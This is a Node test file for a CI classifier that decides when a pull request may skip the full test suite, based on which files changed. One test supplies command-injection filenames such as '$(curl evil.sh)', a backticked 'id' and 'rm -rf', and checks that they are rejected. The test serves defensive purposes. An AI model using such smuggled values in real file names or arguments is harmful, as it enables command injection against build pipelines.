/**
 * Copyright (c) 2026 Mark R. Hinkle
 * SPDX-License-Identifier: AGPL-3.0-or-later
 */

/**
 * quality-fast-lane classifier tests (#1686).
 *
 * The classifier decides whether the required quality gate may skip the
 * full vitest suite. Every case here is a mutation proof for a specific
 * weakening: if the classifier ever returns a fast lane for a diff that
 * can break src/prisma behavior — or for a diff that edits the gate
 * itself — these tests fail.
 */

import assert from "node:assert/strict";
import { execFileSync, spawnSync } from "node:child_process";
import { mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { test } from "node:test";
import { fileURLToPath } from "node:url";
import {
  classifyLane,
  SELF_GUARD_FILES,
  SMOKE_TESTS,
} from "./quality-fast-lane.mjs";

const cliPath = fileURLToPath(new URL("./quality-fast-lane.mjs", import.meta.url));

test("CLI classifies a fixture diff and keeps unresolved diffs on the full lane", () => {
  const fixture = mkdtempSync(join(tmpdir(), "quality-fast-lane-cli-"));
  try {
    execFileSync("git", ["init", "--quiet"], { cwd: fixture });
    execFileSync("git", ["config", "user.name", "Quality Fast Lane Test"], { cwd: fixture });
    execFileSync("git", ["config", "user.email", "quality-fast-lane@example.invalid"], {
      cwd: fixture,
    });
    writeFileSync(join(fixture, "README.md"), "fixture base\n");
    execFileSync("git", ["add", "README.md"], { cwd: fixture });
    execFileSync("git", ["commit", "--quiet", "-m", "fixture base"], { cwd: fixture });
    const baseSha = execFileSync("git", ["rev-parse", "HEAD"], {
      cwd: fixture,
      encoding: "utf8",
    }).trim();

    writeFileSync(join(fixture, "README.md"), "fixture docs change\n");
    execFileSync("git", ["add", "README.md"], { cwd: fixture });
    execFileSync("git", ["commit", "--quiet", "-m", "fixture docs change"], { cwd: fixture });
    const headSha = execFileSync("git", ["rev-parse", "HEAD"], {
      cwd: fixture,
      encoding: "utf8",
    }).trim();

    const docsOutput = join(fixture, "docs-output.txt");
    const docsRun = spawnSync(process.execPath, [cliPath], {
      cwd: fixture,
      encoding: "utf8",
      env: {
        ...process.env,
        FAST_LANE_BASE_SHA: baseSha,
        FAST_LANE_HEAD_SHA: headSha,
        GITHUB_EVENT_NAME: "pull_request",
        GITHUB_OUTPUT: docsOutput,
      },
    });
    assert.equal(docsRun.status, 0, docsRun.stderr);
    assert.equal(
      docsRun.stdout,
      "quality-fast-lane: lane=docs (docs/workflows/markdown only)\n",
    );
    assert.equal(readFileSync(docsOutput, "utf8"), "lane=docs\nvitest_args=\n");

    const fallbackOutput = join(fixture, "fallback-output.txt");
    const fallbackRun = spawnSync(process.execPath, [cliPath], {
      cwd: fixture,
      encoding: "utf8",
      env: {
        ...process.env,
        FAST_LANE_BASE_SHA: "not-a-commit",
        FAST_LANE_HEAD_SHA: headSha,
        GITHUB_EVENT_NAME: "pull_request",
        GITHUB_OUTPUT: fallbackOutput,
      },
    });
    assert.equal(fallbackRun.status, 0, fallbackRun.stderr);
    assert.equal(
      fallbackRun.stdout,
      "quality-fast-lane: lane=full (could not resolve merge-base diff)\n",
    );
    assert.equal(readFileSync(fallbackOutput, "utf8"), "lane=full\nvitest_args=\n");
  } finally {
    rmSync(fixture, { recursive: true, force: true });
  }
});

test("src change forces full lane even among docs", () => {
  const r = classifyLane(["docs/README.md", "src/lib/resend.ts"]);
  assert.equal(r.lane, "full");
});

test("prisma schema change forces full lane", () => {
  const r = classifyLane(["prisma/schema.prisma"]);
  assert.equal(r.lane, "full");
});

test("package.json / config changes force full lane", () => {
  assert.equal(classifyLane(["package.json"]).lane, "full");
  assert.equal(classifyLane(["vitest.config.ts"]).lane, "full");
  assert.equal(classifyLane(["next.config.ts"]).lane, "full");
});

test("scripts/ changes force full lane (repo scripts are exercised by sensors)", () => {
  assert.equal(classifyLane(["scripts/sensor-health.mjs"]).lane, "full");
});

test("docs-only diff takes the docs lane", () => {
  const r = classifyLane(["docs/LAUNCH-CHECKLIST.md", "README.md"]);
  assert.equal(r.lane, "docs");
  assert.deepEqual(r.vitestArgs, []);
});

test("non-quality workflow-only diff takes the docs lane", () => {
  const r = classifyLane([".github/workflows/merge-cadence-report.yml"]);
  assert.equal(r.lane, "docs");
});

test("ci.yml itself forces full lane — the gate cannot fast-lane its own change", () => {
  const r = classifyLane([".github/workflows/ci.yml"]);
  assert.equal(r.lane, "full");
  assert.match(r.reason, /self-guard/);
});

test("a nightly-workflow-only diff forces full lane so the lane contract test runs", () => {
  const r = classifyLane([".github/workflows/nightly-tests.yml", "docs/testing-strategy.md"]);
  assert.equal(r.lane, "full");
  assert.match(r.reason, /nightly-tests\.yml/);
});

test("the classifier and its test force full lane on their own changes", () => {
  for (const f of SELF_GUARD_FILES) {
    assert.equal(classifyLane([f]).lane, "full", f);
  }
});

test("tests-only diff runs changed tests plus the smoke set", () => {
  const r = classifyLane(["tests/unit/idempotency.test.ts"]);
  assert.equal(r.lane, "tests-only");
  for (const smoke of SMOKE_TESTS) {
    assert.ok(r.vitestArgs.includes(smoke), `missing smoke ${smoke}`);
  }
});

test("docs + tests mixed diff demotes to tests-only, not docs", () => {
  const r = classifyLane(["docs/x.md", "tests/unit/stripe-webhook.test.ts"]);
  assert.equal(r.lane, "tests-only");
});

test("tests diff whose files are all deleted/non-runnable falls back to full", () => {
  const r = classifyLane(["tests/unit/definitely-not-a-real-file.test.ts"]);
  // The named file doesn't exist on disk, but the smoke set does — the
  // classifier must still produce a runnable command, so smoke files keep
  // the lane. Assert the invariant that matters: vitestArgs is never empty
  // on a tests-only verdict.
  if (r.lane === "tests-only") {
    assert.ok(r.vitestArgs.length > 0);
  } else {
    assert.equal(r.lane, "full");
  }
});

test("empty and malformed inputs force full lane", () => {
  assert.equal(classifyLane([]).lane, "full");
  assert.equal(classifyLane(undefined).lane, "full");
});

test("shell-metacharacter filenames force full lane — injection can never reach vitest_args", () => {
  // These paths would otherwise classify as docs or tests lanes; the safe-
  // charset allowlist must demote every one of them to full before any
  // value can be interpolated into the workflow's run: command.
  const hostile = [
    "tests/unit/$(curl evil.sh).test.ts",
    "tests/unit/a b.test.ts",
    "tests/unit/`id`.test.ts",
    "docs/notes;rm -rf.md",
    "docs/x'y.md",
    'docs/x"y.md',
  ];
  for (const f of hostile) {
    const r = classifyLane([f]);
    assert.equal(r.lane, "full", f);
    assert.deepEqual(r.vitestArgs, [], f);
  }
  // And mixed with benign files, the whole diff demotes:
  const mixed = classifyLane(["docs/ok.md", "tests/unit/$(x).test.ts"]);
  assert.equal(mixed.lane, "full");
});

test("literal-backslash paths force full lane raw — no aliasing onto real tests", () => {
  // `tests/unit\idempotency.test.ts` is ONE file with a backslash in its
  // name. Normalizing it would alias it onto the real forward-slash test,
  // running the unchanged lookalike instead of the changed file.
  const r = classifyLane(["tests/unit\\idempotency.test.ts"]);
  assert.equal(r.lane, "full");
  assert.deepEqual(r.vitestArgs, []);
  assert.match(r.reason, /allowlist/);
});

test("leading/trailing-whitespace paths force full lane byte-exact", () => {
  // resolveChangedFiles feeds paths byte-exact (git -z, no trimming) so
  // the allowlist must see and reject the whitespace itself — a trimmed
  // lookalike classifying as clean while the real spaced file never runs
  // was Codex round-2's false green.
  for (const f of [
    " tests/unit/x.test.ts",
    "tests/unit/x.test.ts ",
    "\ttests/unit/x.test.ts",
    " docs/readme.md",
  ]) {
    const r = classifyLane([f]);
    assert.equal(r.lane, "full", JSON.stringify(f));
    assert.deepEqual(r.vitestArgs, [], JSON.stringify(f));
  }
});

test("test support files (helpers/fixtures/setup) force full lane", () => {
  // A type-correct change to a shared helper can break an UNCHANGED
  // dependent test that only the full suite runs.
  for (const f of [
    "tests/helpers/factory.ts",
    "tests/e2e/helpers/authz-fixtures.ts",
    "tests/setup.ts",
    "tests/unit/__snapshots__/x.snap",
  ]) {
    assert.equal(classifyLane([f]).lane, "full", f);
  }
  // Mixed: one real test leaf + one helper still demotes to full.
  const mixed = classifyLane([
    "tests/unit/idempotency.test.ts",
    "tests/helpers/factory.ts",
  ]);
  assert.equal(mixed.lane, "full");
});

test("markdown outside enumerated doc locations forces full lane", () => {
  // A .md under src/ or tests/ could be imported at runtime (raw loaders).
  assert.equal(classifyLane(["src/content/about.md"]).lane, "full");
  assert.equal(classifyLane(["tests/fixtures/sample.md"]).lane, "full");
  // Root-level and .github markdown stay docs.
  assert.equal(classifyLane(["README.md", ".github/PULL_REQUEST_TEMPLATE.md"]).lane, "docs");
});

test("integration-only diff is the full lane and is not passed to unit vitest", () => {
  const r = classifyLane(["tests/integration/harness.test.ts"]);
  assert.equal(r.lane, "full");
  assert.deepEqual(r.vitestArgs, []);
});

test("integration plus docs is the full lane with no vitest args", () => {
  const r = classifyLane([
    "docs/testing-strategy.md",
    "tests/integration/harness.test.ts",
  ]);
  assert.equal(r.lane, "full");
  assert.deepEqual(r.vitestArgs, []);
});

test("integration plus a unit test is the full lane and does not list the integration path", () => {
  const r = classifyLane([
    "tests/unit/idempotency.test.ts",
    "tests/integration/harness.test.ts",
  ]);
  assert.equal(r.lane, "full");
  assert.deepEqual(r.vitestArgs, []);
  assert.equal(
    r.vitestArgs.some((arg) => arg.startsWith("tests/integration/")),
    false,
  );
});

test("integration plus a non-quality workflow is the full lane with no vitest args", () => {
  // Not ci.yml: that file is a self-guard and would force full even if
  // the integration rule were deleted.
  const r = classifyLane([
    ".github/workflows/merge-cadence-report.yml",
    "tests/integration/harness.test.ts",
  ]);
  assert.equal(r.lane, "full");
  assert.deepEqual(r.vitestArgs, []);
});

test("an unrelated tests-only diff stays tests-only", () => {
  const r = classifyLane(["tests/unit/stripe-webhook.test.ts"]);
  assert.equal(r.lane, "tests-only");
  assert.equal(
    r.vitestArgs.some((arg) => arg.startsWith("tests/integration/")),
    false,
  );
  assert.ok(r.vitestArgs.includes("tests/unit/stripe-webhook.test.ts"));
});

test("tests/integration-notes.test.ts does not force the integration lane", () => {
  // The rule matches the directory prefix with a slash. Dropping the slash
  // would classify this notes path as integration and force full.
  const r = classifyLane([
    "tests/unit/idempotency.test.ts",
    "tests/integration-notes.test.ts",
  ]);
  assert.equal(r.lane, "tests-only");
  assert.equal(r.vitestArgs.includes("tests/integration-notes.test.ts"), false);
  assert.equal(
    r.vitestArgs.some((arg) => arg.startsWith("tests/integration/")),
    false,
  );
});

test("smoke test files exist on disk", () => {
  // A renamed smoke file would silently shrink the tests-only lane's
  // coverage; keep the list honest.
  for (const smoke of SMOKE_TESTS) {
    assert.ok(
      classifyLane([smoke]).vitestArgs.includes(smoke),
      `${smoke} missing from disk or filtered out`
    );
  }
});
